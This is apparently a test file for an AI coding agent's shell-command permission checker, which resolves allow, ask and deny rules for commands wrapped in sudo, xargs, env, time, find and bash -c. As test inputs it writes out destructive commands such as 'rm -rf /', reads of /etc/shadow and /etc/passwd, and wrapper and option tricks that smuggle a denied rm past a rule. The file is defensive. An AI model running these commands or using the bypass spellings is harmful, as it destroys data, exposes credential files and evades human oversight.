    const policy = { "*": "allow", "rm /tmp/agent-builds/*": "deny" } as const;

    it.each([
      "fd -C sub -x rm sub/a",
      "fd -x rm sub/a \\; -C sub",
      "sudo fd -x rm sub/a \\; -C sub",
      "time fd -x rm sub/a \\; -C sub",
      "parallel --wd=sub rm sub/a ::: x",
    ])(
      "keeping a relative deny for %s, which may run its command elsewhere",
      (wrapped) => {
        const result = decide(
          { "*": "allow", "rm sub/*": "deny", [`rm ${cwd}/sub/*`]: "allow" },
          wrapped,
        );
        expect(result.state).toBe("deny");
        expect(result.matchedPattern).toBe("rm sub/*");
      },
    );

    it.each([
      "sudo rm agent-builds/x",
      "xargs rm agent-builds/x",
      "time rm agent-builds/x",
      "time sudo rm agent-builds/x",
    ])("behind %s", (wrapped) => {
      const result = decide(policy, `cd /tmp && ${wrapped}`);
      expect({
        state: result.state,
        command: result.command,
        matchedPattern: result.matchedPattern,
        matchedSpelling: result.matchedSpelling,
      }).toEqual({
        state: "deny",
        command: wrapped,
        matchedPattern: "rm /tmp/agent-builds/*",
        matchedSpelling: "rm /tmp/agent-builds/x",
      });
    });

    it("but not for a command find runs in each match's directory", () => {
      // `-execdir` runs `rm sub/a` beside each match, so the working
      // directory's absolute spelling names a different file; `-exec` runs
      // it here, so the later absolute allow lifts the deny as for `rm sub/a`.
      const lifted = {
        "*": "allow",
        "rm sub/*": "deny",
        [`rm ${cwd}/sub/*`]: "allow",
      } as const;
      const elsewhere = decide(lifted, "find . -execdir rm sub/a \\;");
      expect(elsewhere.state).toBe("deny");
      expect(elsewhere.matchedPattern).toBe("rm sub/*");
      const here = decide(lifted, "find . -exec rm sub/a \\;");
      expect(here.state).toBe("ask");
      expect(here.matchedPattern).toBe("<indirection-bash-wrapper>");
    });

    it("and lifts it where a later absolute allow lifts the bare command's", () => {
      const lifted = {
        "*": "allow",
        "rm agent-builds/*": "deny",
        "rm /tmp/agent-builds/*": "allow",
      } as const;
      expect(decide(lifted, "cd /tmp && rm agent-builds/x").state).toBe(
        "allow",
      );
      expect(decide(lifted, "cd /tmp && time rm agent-builds/x").state).toBe(
        "allow",
      );
      const floored = decide(lifted, "cd /tmp && sudo rm agent-builds/x");
      expect(floored.state).toBe("ask");
      expect(floored.matchedPattern).toBe("<indirection-bash-wrapper>");
    });

    describe("matching a pattern-first command's pattern as typed", () => {
      const patterned = {
        "*": "allow",
        "sed s/a/*": "deny",
        [`sed ${cwd}/*`]: "allow",
      } as const;

      it("for the bare command, whose collector skips the pattern", () => {
        expect(decide(patterned, "sed s/a/b/ f").state).toBe("deny");
      });

      // A wrapper's arguments are collected as plain arguments, so the
      // pattern of a pattern-first command behind it is spelled as a path
      // (#1186).
      it.fails("behind a wrapper, as for the bare command", () => {
        expect(decide(patterned, "time sed s/a/b/ f").state).toBe("deny");
      });
    });

    it("but not inside an inline shell's payload, whose words are unresolved", () => {
      const result = decide(policy, "cd /tmp && bash -c 'rm agent-builds/x'");
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("<opaque-bash-wrapper>");
    });
  });

  it.each([
    "fd -x cat b/a \\; -C sub",
    "sudo fd -x cat b/a \\; -C sub",
    "time fd -x cat b/a \\; -C sub",
  ])(
    "asks for a reader %s runs in another directory, as the bare reader asks",
    (command) => {
      // `cat` is a pure reader, so the wrapper resolves by its rule; behind
      // `-C sub` it reads `sub/b/a`, which the working directory's absolute
      // spelling would misname.
      const result = decide(
        { "*": "allow", "cat *": "ask", [`cat ${cwd}/b/a`]: "allow" },
        command,
      );
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("cat *");
    },
  );

  it.each(["time rm x \\; /etc/passwd", "timeout 5 rm x + /etc/passwd"])(
    "denies the whole command %s runs, past a word only find or fd ends on",
    (command) => {
      const result = decide({ "*": "allow", "rm *passwd": "deny" }, command);
      expect(result.state).toBe("deny");
      expect(result.matchedPattern).toBe("rm *passwd");
    },
  );

  describe("decides an execution modifier's command in its absolute spelling", () => {
    it.each([
      "time rm agent-builds/x",
      "timeout 5 rm agent-builds/x",
      "nice -n 5 rm agent-builds/x",
    ])("asking for %s on the absolute ask", (wrapped) => {
      const result = decide(
        { "*": "allow", "rm /tmp/agent-builds/*": "ask" },
        `cd /tmp && ${wrapped}`,
      );
      expect({
        state: result.state,
        command: result.command,
        matchedPattern: result.matchedPattern,
        matchedSpelling: result.matchedSpelling,
        floorExemption: result.floorExemption,
      }).toEqual({
        state: "ask",
        command: wrapped,
        matchedPattern: "rm /tmp/agent-builds/*",
        matchedSpelling: "rm /tmp/agent-builds/x",
        floorExemption: "execution-modifier",
      });
    });

    describe("under an absolute allow after the broader ask", () => {
      const policy = {
        "*": "allow",
        "rm *": "ask",
        "rm /tmp/agent-builds/*": "allow",
      } as const;

      it("allowing it, as the bare command is allowed", () => {
        const result = decide(policy, "cd /tmp && time rm agent-builds/x");
        expect(result.state).toBe("allow");
        expect(decide(policy, "cd /tmp && rm agent-builds/x").state).toBe(
          "allow",
        );
      });

      it("keeping the floor on a wrapper that is not exempt", () => {
        const result = decide(policy, "cd /tmp && sudo rm agent-builds/x");
        expect(result.state).toBe("ask");
        expect(result.matchedPattern).toBe("<indirection-bash-wrapper>");
      });

      it("asking for a glob, which is matched as typed", () => {
        const result = decide(policy, "cd /tmp && time rm agent-builds/*");
        expect(result.state).toBe("ask");
        expect(result.matchedPattern).toBe("rm *");
      });
    });

    describe("spelling no command name the bare command leaves as typed", () => {
      it.each([
        ["./deploy.sh prod", { "./deploy.sh *": "ask", "/tmp/*": "allow" }],
        ["src --help", { "src *": "ask", [`${cwd}/*`]: "allow" }],
      ] as const)(
        "so time %s asks as the bare command does",
        (inner, rules) => {
          const policy: Record<string, PermissionState> = {
            "*": "allow",
            ...rules,
          };
          const prefix = inner.startsWith("./") ? "cd /tmp && " : "";
          const bare = decide(policy, `${prefix}${inner}`);
          const wrapped = decide(policy, `${prefix}time ${inner}`);
          expect(bare.state).toBe("ask");
          expect({
            state: wrapped.state,
            matchedPattern: wrapped.matchedPattern,
          }).toEqual({ state: "ask", matchedPattern: bare.matchedPattern });
        },
      );
    });

    it("never relieves an ask on the wrapper's own text", () => {
      const result = decide(
        { "*": "ask", "cd *": "allow", "rm /tmp/agent-builds/*": "allow" },
        "cd /tmp && time rm agent-builds/x",
      );
      expect(result.state).toBe("ask");
      expect(result.command).toBe("time rm agent-builds/x");
      expect(result.matchedPattern).toBe("*");
    });
  });
});

describe("resolveBashCommandCheck: the floor that raised an ask", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  describe("a floored ask names its floor", () => {
    it.each([
      ["sudo rm x", "<indirection-bash-wrapper>"],
      ["bash -c 'rm x'", "<opaque-bash-wrapper>"],
    ])("%s", (command, sentinel) => {
      const result = decide({ "*": "allow" }, command);
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe(sentinel);
      expect(result.floor).toBe(sentinel);
    });

    it("a unit the parse could not resolve", () => {
      const result = resolveBashCommandCheck(
        "rm x (",
        [{ text: "rm x", parseUnresolved: true }],
        undefined,
        resolverOver({ "*": "allow" }),
      );
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("<unparsed-bash-subtree>");
      expect(result.floor).toBe("<unparsed-bash-subtree>");
    });

    it("a command the parse matched nothing in", () => {
      const result = resolveBashCommandCheck(
        "( rm x )",
        [],
        undefined,
        resolverOver({ "*": "allow" }),
      );
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("<unparseable-bash-command>");
      expect(result.floor).toBe("<unparseable-bash-command>");
    });
  });

  describe("a chain carries a floor raised on a unit that did not win", () => {
    it("stamps the floored unit's sentinel on the rule-asking winner", () => {
      const result = decide(
        { "*": "allow", "git push *": "ask" },
        "git push origin main && sudo rm x",
      );
      expect(result.state).toBe("ask");
      expect(result.command).toBe("git push origin main");
      expect(result.matchedPattern).toBe("git push *");
      expect(result.floor).toBe("<indirection-bash-wrapper>");
    });

    it("leaves out a floored unit the session already granted", () => {
      const result = decide(
        { "*": "allow", "git push *": "ask" },
        "git push origin main && sudo rm x",
        [sessionRule("bash", "sudo rm x")],
      );
      expect(result.state).toBe("ask");
      expect(result.command).toBe("git push origin main");
      expect(result.floor).toBeUndefined();
    });
  });

  describe("no floor raised", () => {
    it("a deny winner carries none, even beside a floored unit", () => {
      const result = decide(
        { "*": "allow", "rm *": "deny" },
        "sudo touch y && rm x",
      );
      expect(result.state).toBe("deny");
      expect(result.floor).toBeUndefined();
    });

    it("an execution-modifier wrapper resolved by its inner command", () => {
      const result = decide({ "*": "allow", "rm *": "ask" }, "time rm x");
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("rm *");
      expect(result.floor).toBeUndefined();
    });

    it("a plain rule ask", () => {
      const result = decide({ "*": "ask" }, "rm x");
      expect(result.state).toBe("ask");
      expect(result.floor).toBeUndefined();
    });
  });
});

describe("resolveBashCommandCheck: the units a chain leaves asking", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  describe("an asking chain lists every unit it could not resolve", () => {
    it("lists each rule-asking unit in chain order", () => {
      const result = decide({ "*": "ask" }, "ls && rm -rf /tmp/x");
      expect(result.askingUnits).toStrictEqual([
        { command: "ls", matchedPattern: "*" },
        { command: "rm -rf /tmp/x", matchedPattern: "*" },
      ]);
    });

    it("leaves out a unit the child's own rule allowed", () => {
      const result = decide(
        { "*": "ask", "ls*": "allow" },
        "ls && rm -rf /tmp/x",
      );
      expect(result.askingUnits).toStrictEqual([
        { command: "rm -rf /tmp/x", matchedPattern: "*" },
      ]);
    });

    it("names each unit's own floor", () => {
      const result = decide(
        { "*": "allow", "git push *": "ask" },
        "git push origin main && sudo rm y",
      );
      expect(result.askingUnits).toStrictEqual([
        { command: "git push origin main", matchedPattern: "git push *" },
        {
          command: "sudo rm y",
          matchedPattern: "<indirection-bash-wrapper>",
          floor: "<indirection-bash-wrapper>",
          executedCommands: [{ command: "rm y" }],
        },
      ]);
    });

    it("leaves out a unit the session already granted", () => {
      const result = decide(
        { "*": "allow", "git push *": "ask" },
        "git push origin main && sudo rm y",
        [sessionRule("bash", "sudo rm y")],
      );
      expect(result.askingUnits).toStrictEqual([
        { command: "git push origin main", matchedPattern: "git push *" },
      ]);
    });

    it("names an unresolved subtree by the whole command", () => {
      const result = resolveBashCommandCheck(
        "rm x (",
        [{ text: "rm x", parseUnresolved: true }],
        undefined,
        resolverOver({ "*": "allow" }),
      );
      expect(result.askingUnits).toStrictEqual([
        {
          command: "rm x (",
          matchedPattern: "<unparsed-bash-subtree>",
          floor: "<unparsed-bash-subtree>",
        },
      ]);
    });
  });

  describe("each unit carries the spellings of the command it names", () => {
    const home = homedir();
    const cwd = process.cwd();

    it("a unit typed with a home prefix", () => {
      const result = decide({ "*": "ask" }, "~/bin/x");
      expect(result.askingUnits).toStrictEqual([
        {
          command: "~/bin/x",
          spellings: [`${home}/bin/x`],
          matchedPattern: "*",
        },
      ]);
    });

    it("only the spelled unit of a chain", () => {
      const result = decide({ "*": "ask" }, "ls && ~/bin/x");
      expect(result.askingUnits).toStrictEqual([
        { command: "ls", matchedPattern: "*" },
        {
          command: "~/bin/x",
          spellings: [`${home}/bin/x`],
          matchedPattern: "*",
        },
      ]);
    });

    it("a floored wrapper, beside its floor", () => {
      const result = decide({ "*": "allow" }, "sudo ~/bin/x");
      expect(result.askingUnits).toStrictEqual([
        {
          command: "sudo ~/bin/x",
          spellings: [`sudo ${home}/bin/x`],
          matchedPattern: "<indirection-bash-wrapper>",
          floor: "<indirection-bash-wrapper>",
          executedCommands: [
            { command: "~/bin/x", spellings: [`${home}/bin/x`] },
          ],
        },
      ]);
    });

    it("an exempt wrapper, by its own text", () => {
      const result = decide(
        { "*": "allow", "rm *": "ask" },
        "time rm builds/x",
      );
      expect(result.askingUnits).toStrictEqual([
        {
          command: "time rm builds/x",
          spellings: [`time rm ${cwd}/builds/x`],
          matchedPattern: "rm *",
          executedCommands: [
            { command: "rm builds/x", spellings: [`rm ${cwd}/builds/x`] },
          ],
        },
      ]);
    });

    it("none on an unresolved subtree, which names the whole command", () => {
      const result = resolveBashCommandCheck(
        "~/bin/x (",
        [{ text: "~/bin/x", spellings: ["/h/bin/x"], parseUnresolved: true }],
        undefined,
        resolverOver({ "*": "allow" }),
      );
      expect(result.askingUnits).toStrictEqual([
        {
          command: "~/bin/x (",
          matchedPattern: "<unparsed-bash-subtree>",
          floor: "<unparsed-bash-subtree>",
        },
      ]);
    });
  });

  describe("each wrapper unit carries the commands it runs", () => {
    it("nested where a command it runs is a wrapper in turn", () => {
      const result = decide({ "*": "ask" }, "bash -c 'sudo rm x'");
      expect(result.askingUnits).toStrictEqual([
        {
          command: "bash -c 'sudo rm x'",
          matchedPattern: "*",
          floor: "<opaque-bash-wrapper>",
          executedCommands: [
            { command: "sudo rm x", executedCommands: [{ command: "rm x" }] },
          ],
        },
      ]);
    });

    it("only on the wrapper unit of a chain", () => {
      const result = decide({ "*": "ask" }, "ls && sudo rm x");
      expect(result.askingUnits).toStrictEqual([
        { command: "ls", matchedPattern: "*" },
        {
          command: "sudo rm x",
          matchedPattern: "*",
          floor: "<indirection-bash-wrapper>",
          executedCommands: [{ command: "rm x" }],
        },
      ]);
    });

    it("still, on an unresolved subtree that names the whole command", () => {
      // An exempt wrapper keeps its `allow`, so the unresolved-subtree floor,
      // not the wrapper floor, raises the ask.
      const result = resolveBashCommandCheck(
        "time rm x (",
        [
          {
            text: "time rm x",
            parseUnresolved: true,
            wrapperKind: "indirection",
            executedUnit: "rm x",
            floorExemption: "execution-modifier",
            executedCommandUnits: [{ text: "rm x" }],
          },
        ],
        undefined,
        resolverOver({ "*": "allow" }),
      );
      expect(result.askingUnits).toStrictEqual([
        {
          command: "time rm x (",
          matchedPattern: "<unparsed-bash-subtree>",
          floor: "<unparsed-bash-subtree>",
          executedCommands: [{ command: "rm x" }],
        },
      ]);
    });
  });

  describe("each asking unit carries the floor its allow takes", () => {
    it("names an indirection wrapper's floor though its own rule asked", () => {
      const result = decide({ "*": "ask" }, "sudo rm x");
      expect(result.askingUnits).toStrictEqual([
        {
          command: "sudo rm x",
          matchedPattern: "*",
          floor: "<indirection-bash-wrapper>",
          executedCommands: [{ command: "rm x" }],
        },
      ]);
    });

    it.each([
      ["bash -c 'git status'", "git status"],
      ["eval ls", "ls"],
    ])(
      "names an opaque payload's floor on %s though its own rule asked",
      (command, executed) => {
        const result = decide({ "*": "ask" }, command);
        expect(result.askingUnits).toStrictEqual([
          {
            command,
            matchedPattern: "*",
            floor: "<opaque-bash-wrapper>",
            executedCommands: [{ command: executed }],
          },
        ]);
      },
    );

    it("names the unresolved-subtree floor on every unit of a partly parsed command", () => {
      const result = decide(
        { "*": "ask" },
        "git commit -F - <<'MSG' 2>&1 | tail -4\nmsg\nMSG",
      );
      const floors = new Set(result.askingUnits?.map((unit) => unit.floor));
      expect(floors).toStrictEqual(new Set(["<unparsed-bash-subtree>"]));
    });

    it.each(["xargs grep -l foo", "sudo ls", "time rm x", "env", "ls"])(
      "names no floor on %s, which the floor does not cover",
      (command) => {
        const result = decide({ "*": "ask" }, command);
        expect(result.askingUnits).toHaveLength(1);
        expect(result.askingUnits?.[0]).not.toHaveProperty("floor");
      },
    );

    it("names the wrapper floor on a covered wrapper the parse left unresolved", () => {
      const result = resolveBashCommandCheck(
        "sudo rm x (",
        [
          {
            text: "sudo rm x",
            parseUnresolved: true,
            wrapperKind: "indirection",
            executedUnit: "rm x",
            executedCommandUnits: [{ text: "rm x" }],
          },
        ],
        undefined,
        resolverOver({ "*": "ask" }),
      );
      expect(result.askingUnits).toStrictEqual([
        {
          command: "sudo rm x",
          matchedPattern: "*",
          floor: "<indirection-bash-wrapper>",
          executedCommands: [{ command: "rm x" }],
        },
      ]);
    });

    it("names the unresolved-subtree floor on an exempt wrapper the parse left unresolved", () => {
      const result = resolveBashCommandCheck(
        "time rm x (",
        [
          {
            text: "time rm x",
            parseUnresolved: true,
            wrapperKind: "indirection",
            executedUnit: "rm x",
            floorExemption: "execution-modifier",
            executedCommandUnits: [{ text: "rm x" }],
          },
        ],
        undefined,
        resolverOver({ "*": "ask" }),
      );
      expect(result.askingUnits).toStrictEqual([
        {
          command: "time rm x",
          matchedPattern: "*",
          floor: "<unparsed-bash-subtree>",
          executedCommands: [{ command: "rm x" }],
        },
      ]);
    });

    it("keeps the floor the child's allow raised as it was", () => {
      const result = decide({ "*": "allow" }, "sudo rm x");
      expect(result.askingUnits).toStrictEqual([
        {
          command: "sudo rm x",
          matchedPattern: "<indirection-bash-wrapper>",
          floor: "<indirection-bash-wrapper>",
          executedCommands: [{ command: "rm x" }],
        },
      ]);
    });
  });

  describe("no units listed", () => {
    it("a deny winner, even beside a floored unit", () => {
      const result = decide(
        { "*": "allow", "rm *": "deny" },
        "sudo touch y && rm x",
      );
      expect(result.state).toBe("deny");
      expect(result).not.toHaveProperty("askingUnits");
    });

    it("an all-allow chain", () => {
      const result = decide({ "*": "allow" }, "ls && rm x");
      expect(result.state).toBe("allow");
      expect(result).not.toHaveProperty("askingUnits");
    });

    it("a command the parse matched nothing in", () => {
      const result = resolveBashCommandCheck(
        "( rm x )",
        [],
        undefined,
        resolverOver({ "*": "allow" }),
      );
      expect(result.state).toBe("ask");
      expect(result).not.toHaveProperty("askingUnits");
    });
  });
});

describe("resolveBashCommandCheck: a session grant covers only the unit it names", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  const policy: Record<string, PermissionState> = {
    "*": "allow",
    "git push *": "ask",
  };

  it("asks for a rule-asking unit that follows the granted one", () => {
    const result = decide(policy, "sudo rm y && git push origin main", [
      sessionRule("bash", "sudo rm y"),
    ]);
    expect(result.state).toBe("ask");
    expect(result.source).toBe("bash");
    expect(result.command).toBe("git push origin main");
    expect(result.matchedPattern).toBe("git push *");
  });

  it("asks for a floored wrapper beside the granted one", () => {
    const result = decide(policy, "sudo rm y && sudo rm z", [
      sessionRule("bash", "sudo rm y"),
    ]);
    expect(result.state).toBe("ask");
    expect(result.command).toBe("sudo rm z");
    expect(result.floor).toBe("<indirection-bash-wrapper>");
  });

  it("allows a lone granted wrapper under the grant's own pattern", () => {
    const result = decide(policy, "sudo rm y", [
      sessionRule("bash", "sudo rm y"),
    ]);
    expect(result.state).toBe("allow");
    expect(result.source).toBe("session");
    expect(result.matchedPattern).toBe("sudo rm y");
    expect(result.floor).toBeUndefined();
  });

  it("allows a chain whose every unit the session granted", () => {
    const result = decide(policy, "sudo rm y && sudo rm z", [
      sessionRule("bash", "sudo rm y"),
      sessionRule("bash", "sudo rm z"),
    ]);
    expect(result.state).toBe("allow");
    expect(result.source).toBe("session");
  });
});

describe("resolveBashCommandCheck: a wrapper running a shell no-op", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  const permissive: Record<string, PermissionState> = {
    "*": "allow",
    "sudo -n true": "allow",
  };

  describe("resolves by the no-op's own rule", () => {
    it.each(["sudo -n true", "sudo -n :", "sudo -n false", "xargs true"])(
      "allows %s under a permissive policy",
      (command) => {
        const result = decide(permissive, command);
        expect(result.state).toBe("allow");
        expect(result.matchedPattern).toBe("*");
        expect(result.floorExemption).toBe("core-reader");
        expect(result.command).toBe(command);
      },
    );

    it("denies when the no-op's own rule denies", () => {
      const result = decide({ "*": "allow", true: "deny" }, "sudo -n true");
      expect(result.state).toBe("deny");
      expect(result.matchedPattern).toBe("true");
    });
  });

  describe("keeps the floor", () => {
    it.each([
      ["sudo true > /tmp/x", "a redirect writes a file"],
      ["sudo sh -c true", "an inline shell's payload is opaque"],
      ["sudo ./true", "a path-qualified head word is never core"],
      ["sudo -n /bin/true", "a path-qualified head word is never core"],
    ])("for %s (%s)", (command) => {
      const result = decide(permissive, command);
      expect(result.state).toBe("ask");
      expect(result.floor).toBeDefined();
    });
  });

  it("never weakens an explicit ask on the wrapper", () => {
    const result = decide({ "*": "allow", "sudo *": "ask" }, "sudo -n true");
    expect(result.state).toBe("ask");
    expect(result.matchedPattern).toBe("sudo *");
  });
});

describe("resolveBashCommandCheck: a sudo layer's own options", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  const policy: Record<string, PermissionState> = {
    "*": "allow",
    "rm *": "deny",
  };

  describe("keeps the floor", () => {
    it.each([
      ["sudo -e cat", "sudoedit writes the file cat as root"],
      ["sudo --edit true", "sudoedit writes the file true as root"],
      ["sudo -ne cat", "a cluster carrying e is sudoedit"],
      ["sudo --ed cat", "an abbreviation of --edit is sudoedit"],
      ["timeout 5 sudo -e cat", "sudoedit behind an outer wrapper"],
      ["sudo -D /etc cat shadow", "cat reads /etc/shadow, not ./shadow"],
      ["sudo -s cat x", "a root shell runs the operand"],
    ])("for %s (%s)", (command) => {
      const result = decide(policy, command);
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("<indirection-bash-wrapper>");
    });
  });

  describe("resolves by the pure reader it runs", () => {
    it.each(["sudo --us root cat x", "sudo -uedward cat", "sudo -E cat x"])(
      "allows %s",
      (command) => {
        const result = decide(policy, command);
        expect(result.state).toBe("allow");
        expect(result.matchedPattern).toBe("*");
        expect(result.floorExemption).toBe("core-reader");
      },
    );
  });
});

describe("resolveBashCommandCheck: env, xargs, and doas option grammars", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  const policy: Record<string, PermissionState> = {
    "*": "allow",
    "rm *": "deny",
  };

  describe("keeps the floor", () => {
    it.each([
      ["xargs -J cat rm x", "-J takes cat as its replstr, so rm runs"],
      ["xargs -J % cat %", "-J may put input in the utility position"],
      ["env -P cat rm x", "rm runs, searched for in cat"],
      ["env --unset rm cat x", "BSD env reads -u nset, so rm runs"],
      ["env -Srm cat", "-S splits rm into the command"],
      ["env -C /etc cat shadow", "cat reads /etc/shadow, not ./shadow"],
      ["env --chdir /etc cat shadow", "cat reads /etc/shadow, not ./shadow"],
      ["env -a cat rm x", "GNU -a takes cat as argv0, so rm runs"],
      ["sudo env -C /etc cat shadow", "cat reads /etc/shadow as root"],
      ["doas -a cat rm x", "OpenBSD -a takes cat as an auth style, so rm runs"],
      ["doas -C /etc/doas.conf cat x", "-C checks a config and runs nothing"],
      ["watch cat x \\; rm y", "sh -c runs cat x, then rm y"],
      ["parallel cat x \\; rm y ::: a", "a shell runs cat x, then rm y"],
    ])("for %s (%s)", (command) => {
      const result = decide(policy, command);
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("<indirection-bash-wrapper>");
    });
  });

  describe("resolves by the pure reader it runs", () => {
    it.each([
      "xargs -0r grep foo",
      "xargs -I{} cat {}",
      "xargs -n1 cat x",
      "xargs --max-args 1 cat",
      "xargs -R 1 cat rm x",
      "xargs -S 255 cat",
      "xargs -I {} -R 1 cat rm x",
      "xargs -d x cat",
      "env -i cat x",
      "env -u FOO cat x",
      "env - cat x",
      "env -iu FOO cat rm x",
      "doas -u root cat x",
      "doas -nu root cat x",
    ])("allows %s", (command) => {
      const result = decide(policy, command);
      expect(result.state).toBe("allow");
      expect(result.matchedPattern).toBe("*");
      expect(result.floorExemption).toBe("core-reader");
    });
  });
});

describe("resolveBashCommandCheck: a wrapper whose executed command a rule denies", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  describe("a peel that names the denied command", () => {
    const policy: Record<string, PermissionState> = {
      "*": "allow",
      "rm *": "deny",
    };

    it.each([
      ["sudo -nu cat rm x", "the cluster's -u takes cat, so rm runs"],
      ["sudo --user cat rm x", "--user takes cat, so rm runs"],
      ["xargs -i rm cat x", "GNU -i takes no following word, so rm runs"],
      ["xargs -l rm cat x", "GNU -l takes no following word, so rm runs"],
      [
        "xargs --max-lines rm cat x",
        "GNU --max-lines takes no following word, so rm runs",
      ],
    ])("denies %s (%s)", (command) => {
      const result = decide(policy, command);
      expect(result.state).toBe("deny");
      expect(result.matchedPattern).toBe("rm *");
      expect(result.command).toBe(command);
    });
  });

  describe("under a catch-all ask", () => {
    const policy: Record<string, PermissionState> = {
      "*": "ask",
      "rm *": "deny",
      "git status": "allow",
    };

    it.each([
      ["rm x", "deny", "rm *"],
      ["for f in a; do rm $f; done", "deny", "rm *"],
      ["echo $(rm x)", "deny", "rm *"],
      ["git status", "allow", "git status"],
      ["time git status", "ask", "*"],
      ["bash -c 'git status'", "ask", "*"],
    ])("decides %s as %s (%s)", (command, state, pattern) => {
      const result = decide(policy, command);
      expect(result.state).toBe(state);
      expect(result.matchedPattern).toBe(pattern);
    });

    it.each([
      "sudo rm x",
      "xargs rm",
      "find . -exec rm {} \\;",
      "bash -c 'rm x'",
      "time rm x",
      "bash -c 'cd /tmp && rm x'",
      "sudo bash -c 'ls; rm x'",
      "xargs -I{} sh -c 'rm {}'",
      "bash -c 'sudo rm x'",
    ])("denies %s past the catch-all", (command) => {
      const result = decide(policy, command);
      expect(result.state).toBe("deny");
      expect(result.matchedPattern).toBe("rm *");
      expect(result.command).toBe(command);
    });

    it("lists only the wrapper as asking when the command it runs asks", () => {
      const result = decide({ "*": "ask", "rm *": "ask" }, "sudo rm x");
      expect(result.state).toBe("ask");
      expect(result.askingUnits?.map((unit) => unit.command)).toEqual([
        "sudo rm x",
      ]);
    });
  });

  describe("under a catch-all allow", () => {
    const policy: Record<string, PermissionState> = {
      "*": "allow",
      "rm *": "deny",
    };

    it.each([
      ["rm x", "deny", "rm *"],
      ["time rm x", "deny", "rm *"],
      ["git status", "allow", "*"],
      ["time git status", "allow", "*"],
      ["bash -c 'git status'", "ask", "<opaque-bash-wrapper>"],
    ])("decides %s as %s (%s)", (command, state, pattern) => {
      const result = decide(policy, command);
      expect(result.state).toBe(state);
      expect(result.matchedPattern).toBe(pattern);
    });

    it.each([
      ["sudo rm x", "<indirection-bash-wrapper>"],
      ["xargs rm", "<indirection-bash-wrapper>"],
      ["find . -exec rm {} \\;", "<indirection-bash-wrapper>"],
      ["bash -c 'rm x'", "<opaque-bash-wrapper>"],
      ["bash -c 'cd /tmp && rm x'", "<opaque-bash-wrapper>"],
      ["sudo bash -c 'ls; rm x'", "<indirection-bash-wrapper>"],
    ])("denies %s rather than flooring it (%s)", (command) => {
      const result = decide(policy, command);
      expect(result.state).toBe("deny");
      expect(result.matchedPattern).toBe("rm *");
    });

    it("reports a timed subshell's denied command where it runs", () => {
      const result = decide(policy, "time (rm x)");
      expect(result.state).toBe("deny");
      expect(result.command).toBe("rm x");
      expect(result.commandContext).toBe("subshell");
    });

    it.each([
      ["timeout --sig KILL 5 rm -rf /", "an abbreviation misplaces rm"],
      ["watch cat x \\; rm y", "the re-parse reads \\; literally"],
      ["env -a cat rm x", "a refused mode names nothing"],
    ])("keeps the floor for %s (%s)", (command) => {
      const result = decide(policy, command);
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("<indirection-bash-wrapper>");
    });
  });

  describe("under a deny-by-default catch-all", () => {
    it("denies a wrapper its own rule allows when the command it runs is denied", () => {
      const result = decide({ "*": "deny", "sudo *": "allow" }, "sudo rm x");
      expect(result.state).toBe("deny");
      expect(result.matchedPattern).toBe("*");
      expect(result.command).toBe("sudo rm x");
    });
  });
});

describe("resolveBashCommandCheck: a computed word in a wrapper's options", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  const policy: Record<string, PermissionState> = {
    "*": "allow",
    "rm *": "deny",
  };

  it.each([
    ["sudo -u $U cat x", 'U="root rm y" runs rm y cat x as root'],
    ["sudo FOO=$Y cat x", 'Y="1 rm y" runs rm y cat x as root'],
    ["env FOO=$Y cat x", 'Y="1 rm y" runs rm y cat x'],
    ["env -u $U cat x", 'U="X rm" runs rm cat x'],
    ["xargs -n $N cat", 'N="1 rm" runs rm cat'],
    ["doas -u $U cat x", 'U="root rm y" runs rm y cat x as root'],
    ["timeout $D cat x", 'D="5 rm" runs rm cat x'],
    ['sudo -u "$U" cat x', "a nameref to an array splits the quoted word"],
  ])("keeps the floor for %s (%s)", (command) => {
    const result = decide(policy, command);
    expect(result.state).toBe("ask");
    expect(result.matchedPattern).toBe("<indirection-bash-wrapper>");
  });
});

describe("resolveBashCommandCheck: an env naming no command", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

  const permissive: Record<string, PermissionState> = { "*": "allow" };

  describe("resolves by its own rule", () => {
    it.each([
      ["env", "env"],
      ["env | rg '^PI_'", "env"],
      ["env -0", "env -0"],
      ["env -i", "env -i"],
      ["env -u FOO", "env -u FOO"],
      ["env -", "env -"],
      ["env FOO=1", "env FOO=1"],
      ["env > /tmp/x", "env"],
    ])("allows %s under a permissive policy", (command, unit) => {
      const result = decide(permissive, command);
      expect(result.state).toBe("allow");
      expect(result.matchedPattern).toBe("*");
      expect(result.floorExemption).toBe("no-command");
      expect(result.command).toBe(unit);
      expect(result.floor).toBeUndefined();
    });
  });

  describe("keeps the floor", () => {
    it.each([
      ["env $X", "a computed word names the command"],
      ['env "$X"', "a computed word names the command"],
      ["env -u $X", 'X="FOO rm" runs rm'],
      ["env -S 'rm x'", "-S splits its value into the command"],
      ["env --unset sh", "BSD env reads -u nset, so sh runs"],
      ["sudo env", "only the outermost layer is read"],
    ])("for %s (%s)", (command) => {
      const result = decide(permissive, command);
      expect(result.state).toBe("ask");
      expect(result.matchedPattern).toBe("<indirection-bash-wrapper>");
    });
  });

  describe("an explicit rule on env", () => {
    it.each(["ask", "deny"] as const)("keeps env: %s", (state) => {
      const result = decide({ "*": "allow", env: state }, "env");
      expect(result.state).toBe(state);
      expect(result.matchedPattern).toBe("env");
    });
  });

  describe("its session suggestion", () => {
    it.each(["env -u FOO", "env FOO=1"])(
      "keeps %s whole, so a grant covers no command behind env",
      (command) => {
        expect(suggestBashPattern(command)).toBe(command);
      },
    );
  });
});

describe("resolveBashCommandCheck: a wrapper's session grant", () => {
  beforeAll(async () => {
    await warmBashParser();
  });

